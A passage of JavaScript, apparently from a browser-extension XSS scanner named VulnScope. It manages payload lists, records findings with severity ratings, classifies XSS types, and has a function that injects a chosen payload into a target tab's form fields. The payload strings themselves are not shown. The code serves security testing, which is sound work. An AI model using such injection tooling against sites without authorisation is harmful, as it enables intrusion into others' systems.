      return;
    }
    
    state.customPayloads.push(payload);
    PAYLOADS.custom.payloads.push(payload);
    added++;
  });
  
  saveState();
  
  input.value = '';
  updateLineCount();
  
  if (added > 0) {
    log('success', `✓ Added ${added} custom payload${added > 1 ? 's' : ''}`);
  }
  if (skipped > 0) {
    log('warning', `Skipped ${skipped} duplicate payload${skipped > 1 ? 's' : ''}`);
  }
  
  // Refresh payload list
  const activeCategory = document.querySelector('.category-btn.active')?.dataset.category;
  if (activeCategory === 'custom' || activeCategory === 'all') {
    renderPayloads(activeCategory);
  }
}

function clearCustomPayloads() {
  if (state.customPayloads.length === 0) {
    log('warning', 'No custom payloads to clear');
    return;
  }
  
  if (confirm(`Clear all ${state.customPayloads.length} custom payloads?`)) {
    state.customPayloads = [];
    PAYLOADS.custom.payloads = [];
    saveState();
    log('info', 'All custom payloads cleared');
    
    // Refresh if viewing custom
    const activeCategory = document.querySelector('.category-btn.active')?.dataset.category;
    if (activeCategory === 'custom' || activeCategory === 'all') {
      renderPayloads(activeCategory);
    }
  }
}

function updateLineCount() {
  const input = document.getElementById('customPayloadInput');
  const lineCountEl = document.getElementById('lineCount');
  
  if (!input || !lineCountEl) return;
  
  const lines = input.value.split('\n').filter(line => line.trim().length > 0);
  lineCountEl.textContent = `${lines.length} payload${lines.length !== 1 ? 's' : ''}`;
}

function importPayloads() {
  const input = document.createElement('input');
  input.type = 'file';
  input.accept = '.json,.txt,.csv';
  input.onchange = async (e) => {
    const file = e.target.files[0];
    if (!file) return;
    
    const text = await file.text();
    let payloads = [];
    let added = 0;
    let skipped = 0;
    
    try {
      // Try JSON first
      const parsed = JSON.parse(text);
      if (Array.isArray(parsed)) {
        payloads = parsed.map(p => typeof p === 'string' ? p.trim() : String(p).trim());
      } else if (typeof parsed === 'object' && parsed.payloads) {
        payloads = parsed.payloads.map(p => typeof p === 'string' ? p.trim() : String(p).trim());
      }
    } catch (e) {
      // Try as line-separated text
      payloads = text.split('\n').map(l => l.trim()).filter(l => l.length > 0);
    }
    
    // Filter and add
    payloads.forEach(payload => {
      if (!payload || state.customPayloads.includes(payload)) {
        skipped++;
        return;
      }
      state.customPayloads.push(payload);
      PAYLOADS.custom.payloads.push(payload);
      added++;
    });
    
    saveState();
    
    if (added > 0) {
      log('success', `✓ Imported ${added} payload${added > 1 ? 's' : ''} from ${file.name}`);
    }
    if (skipped > 0) {
      log('info', `Skipped ${skipped} duplicate/empty entries`);
    }
    
    // Switch to custom category and refresh
    document.querySelectorAll('.category-btn').forEach(b => b.classList.remove('active'));
    document.querySelector('[data-category="custom"]')?.classList.add('active');
    renderPayloads('custom');
  };
  input.click();
}

function exportPayloads() {
  // Export all payloads (built-in + custom) or just custom based on current view
  const activeCategory = document.querySelector('.category-btn.active')?.dataset.category || 'all';
  
  let payloadsToExport = [];
  let filename = 'vulnscope-payloads';
  
  if (activeCategory === 'custom') {
    payloadsToExport = state.customPayloads;
    filename = 'vulnscope-custom-payloads';
  } else if (activeCategory === 'all') {
    // Export all
    Object.values(PAYLOADS).forEach(cat => {
      payloadsToExport.push(...cat.payloads);
    });
    filename = 'vulnscope-all-payloads';
  } else if (PAYLOADS[activeCategory]) {
    payloadsToExport = PAYLOADS[activeCategory].payloads;
    filename = `vulnscope-${activeCategory}-payloads`;
  }
  
  if (payloadsToExport.length === 0) {
    log('warning', 'No payloads to export');
    return;
  }
  
  const data = JSON.stringify(payloadsToExport, null, 2);
  downloadFile(`${filename}.json`, data, 'application/json');
  log('success', `Exported ${payloadsToExport.length} payloads to ${filename}.json`);
}

// ============ FINDINGS ============
function addFinding(finding) {
  // Check for duplicate
  const isDupe = state.findings.some(f => 
    f.type === finding.type && 
    f.marker === finding.marker && 
    f.context?.type === finding.context?.type &&
    f.context?.position === finding.context?.position
  );
  
  if (isDupe) return;
  
  finding.id = Date.now() + Math.random();
  state.findings.push(finding);
  updateFindingsBadge();
  saveState();
  renderFindings();
}

function updateFindingsBadge() {
  document.getElementById('findingsBadge').textContent = state.findings.length;
}

function filterFindings() {
  renderFindings();
}

function renderFindings() {
  const container = document.getElementById('findingsList');
  const filter = document.getElementById('findingsFilter').value;
  
  let findings = [...state.findings];
  
  if (filter !== 'all') {
    if (['critical', 'high', 'medium', 'low'].includes(filter)) {
      findings = findings.filter(f => f.severity === filter);
    } else {
      findings = findings.filter(f => f.xssType?.toLowerCase().includes(filter));
    }
  }
  
  if (findings.length === 0) {
    container.innerHTML = '<div class="empty-state"><div class="empty-icon">🔒</div><h3>No Findings</h3><p>Use the Snapshot Analyzer or URL Scanner to find vulnerabilities</p></div>';
    return;
  }
  
  container.innerHTML = findings.map(f => `
    <div class="finding-card severity-${f.severity}">
      <div class="finding-header">
        <span class="severity-badge ${f.severity}">${f.severity.toUpperCase()}</span>
        <span class="finding-type">${f.xssType || f.type}</span>
        <span class="finding-context">${f.context?.type || ''}</span>
        <span class="finding-time">${new Date(f.timestamp).toLocaleString()}</span>
      </div>
      
      <div class="finding-body">
        ${f.url ? `<div class="finding-row"><label>URL:</label><a href="${escapeAttr(f.url)}" target="_blank">${escapeHtml(f.url.substring(0, 100))}${f.url.length > 100 ? '...' : ''}</a></div>` : ''}
        ${f.paramName ? `<div class="finding-row"><label>Parameter:</label><span>${escapeHtml(f.paramName)}</span></div>` : ''}
        ${f.context ? `<div class="finding-row"><label>Context:</label><span>${getContextDescription(f.context)}</span></div>` : ''}
        ${f.context?.snippet ? `<div class="finding-row"><label>Evidence:</label><pre class="code-snippet">${highlightMarker(escapeHtml(f.context.snippet), f.marker)}</pre></div>` : ''}
        
        <div class="finding-row">
          <label>Suggested Payloads:</label>
          <div class="suggested-payloads">
            ${(f.context ? getSuggestedPayloads(f.context).slice(0, 3) : []).map(p => `
              <div class="suggested-payload" onclick="copyPayload(this)" data-payload="${escapeAttr(p)}">
                <code>${escapeHtml(p)}</code>
                <button class="copy-btn">Copy</button>
              </div>
            `).join('')}
          </div>
        </div>
      </div>
      
      <div class="finding-actions">
        <button class="btn btn-sm btn-secondary" onclick="retestFinding('${f.id}')">Retest</button>
        <button class="btn btn-sm btn-ghost" onclick="deleteFinding('${f.id}')">Delete</button>
      </div>
    </div>
  `).join('');
}

function exportFindings() {
  const report = {
    generated: new Date().toISOString(),
    target: state.targetUrl,
    totalFindings: state.findings.length,
    findings: state.findings.map(f => ({
      ...f,
      suggestedPayloads: f.context ? getSuggestedPayloads(f.context).slice(0, 5) : []
    }))
  };
  downloadFile('vulnscope-report.json', JSON.stringify(report, null, 2), 'application/json');
  log('success', 'Report exported');
}

function clearFindings() {
  if (confirm('Clear all findings?')) {
    state.findings = [];
    updateFindingsBadge();
    renderFindings();
    saveState();
    log('info', 'Findings cleared');
  }
}

function deleteFinding(id) {
  state.findings = state.findings.filter(f => f.id != id);
  updateFindingsBadge();
  renderFindings();
  saveState();
}

function retestFinding(id) {
  const finding = state.findings.find(f => f.id == id);
  if (finding?.url) {
    window.open(finding.url, '_blank');
  }
}

function detectXSSType(context) {
  if (context.type === 'html' && !context.encoding.anglesEncoded) {
    return 'Reflected XSS (HTML)';
  } else if (context.type === 'event_handler') {
    return 'Stored XSS (Event Handler)';
  } else if (context.type === 'javascript') {
    return 'XSS (JavaScript Context)';
  } else if (context.type === 'attribute') {
    return 'XSS (Attribute Context)';
  } else if (context.type === 'angular') {
    return 'AngularJS XSS';
  }
  return 'Potential XSS';
}

function calculateSeverity(context) {
  if (!context) return 'low';
  
  if (context.type === 'html' && !context.encoding.anglesEncoded) {
    return 'critical';
  } else if (context.type === 'event_handler') {
    if (context.encoding.backslashEscaped) {
      return 'high'; // Exploitable with HTML entities
    }
    return 'critical';
  } else if (context.type === 'javascript') {
    if (context.encoding.backslashEscaped) {
      return 'medium';
    }
    return 'high';
  } else if (context.type === 'attribute') {
    return 'high';
  }
  return 'medium';
}

// ============ CONSOLE ============
function log(type, message) {
  const output = document.getElementById('consoleOutput');
  const timestamp = new Date().toLocaleTimeString();
  
  const line = document.createElement('div');
  line.className = `console-line ${type}`;
  line.innerHTML = `<span class="timestamp">[${timestamp}]</span> ${escapeHtml(message)}`;
  
  output.appendChild(line);
  output.scrollTop = output.scrollHeight;
  
  // Also log to browser console
  console.log(`[VulnScope] ${message}`);
}

function clearConsole() {
  document.getElementById('consoleOutput').innerHTML = '';
  log('info', 'Console cleared');
}

function toggleConsole() {
  const body = document.getElementById('consoleBody');
  const icon = document.querySelector('.console-toggle-icon');
  
  state.consoleExpanded = !state.consoleExpanded;
  
  if (state.consoleExpanded) {
    body.style.display = 'block';
    icon.textContent = '▼';
  } else {
    body.style.display = 'none';
    icon.textContent = '▲';
  }
}

// ============ UTILITIES ============
function updateStatus(id, success, text) {
  const el = document.getElementById(id);
  el.innerHTML = `<span class="dot"></span> ${text}`;
  el.className = `status-indicator ${success ? 'success' : ''}`;
}

function escapeHtml(str) {
  if (!str) return '';
  const div = document.createElement('div');
  div.textContent = str;
  return div.innerHTML;
}

function escapeAttr(str) {
  if (!str) return '';
  return str.replace(/&/g, '&amp;').replace(/"/g, '&quot;').replace(/'/g, '&#39;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
}

function highlightMarker(html, marker) {
  if (!marker) return html;
  try {
    const escaped = escapeHtml(marker);
    const regex = new RegExp(`(${escaped.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')})`, 'gi');
    return html.replace(regex, '<mark class="marker-highlight">$1</mark>');
  } catch (e) {
    return html;
  }
}

function formatBytes(bytes) {
  if (bytes < 1024) return bytes + ' bytes';
  return (bytes / 1024).toFixed(1) + ' KB';
}

function downloadFile(filename, content, type) {
  const blob = new Blob([content], { type });
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url;
  a.download = filename;
  a.click();
  URL.revokeObjectURL(url);
}

function delay(ms) {
  return new Promise(resolve => setTimeout(resolve, ms));
}

function saveState() {
  try {
    chrome.storage.local.set({
      vulnscope_findings: state.findings,
      vulnscope_custom_payloads: state.customPayloads
    });
  } catch (e) {
    console.error('Failed to save state:', e);
  }
}

function loadState() {
  try {
    chrome.storage.local.get(['vulnscope_findings', 'vulnscope_custom_payloads'], (data) => {
      if (data.vulnscope_findings) {
        state.findings = data.vulnscope_findings;
        updateFindingsBadge();
      }
      if (data.vulnscope_custom_payloads) {
        state.customPayloads = data.vulnscope_custom_payloads;
        PAYLOADS.custom.payloads = state.customPayloads;
      }
      renderFindings();
    });
  } catch (e) {
    console.error('Failed to load state:', e);
  }
}

async function refreshTarget() {
  if (state.targetTabId) {
    try {
      await chrome.tabs.reload(state.targetTabId);
      log('info', 'Target page refreshed');
    } catch (e) {
      log('error', 'Could not refresh target');
    }
  }
}

// ============ GLOBAL FUNCTIONS ============
window.copyPayload = function(el) {
  const payload = el.dataset?.payload || el.closest('[data-payload]')?.dataset?.payload;
  if (payload) {
    navigator.clipboard.writeText(payload);
    log('success', 'Copied to clipboard: ' + payload.substring(0, 50) + (payload.length > 50 ? '...' : ''));
    
    // Visual feedback
    const btn = el.classList.contains('copy-btn') ? el : el.querySelector('.copy-btn');
    if (btn) {
      const original = btn.textContent;
      btn.textContent = '✓';
      setTimeout(() => btn.textContent = original, 1000);
    }
  }
};

window.selectPayloadCard = function(el) {
  document.querySelectorAll('.payload-card').forEach(c => c.classList.remove('selected'));
  el.classList.add('selected');
};

window.testPayload = async function(payload) {
  if (!state.targetTabId) {
    log('error', 'No target tab');
    return;
  }
  
  try {
    await chrome.tabs.sendMessage(state.targetTabId, {
      action: 'INJECT_PAYLOAD',
      payload: payload
    });
    log('success', 'Payload injected into form fields');
    log('info', 'Now submit the form manually');
  } catch (e) {
    log('error', `Injection failed: ${e.message}`);
  }
};

window.deleteFinding = deleteFinding;
window.retestFinding = retestFinding;
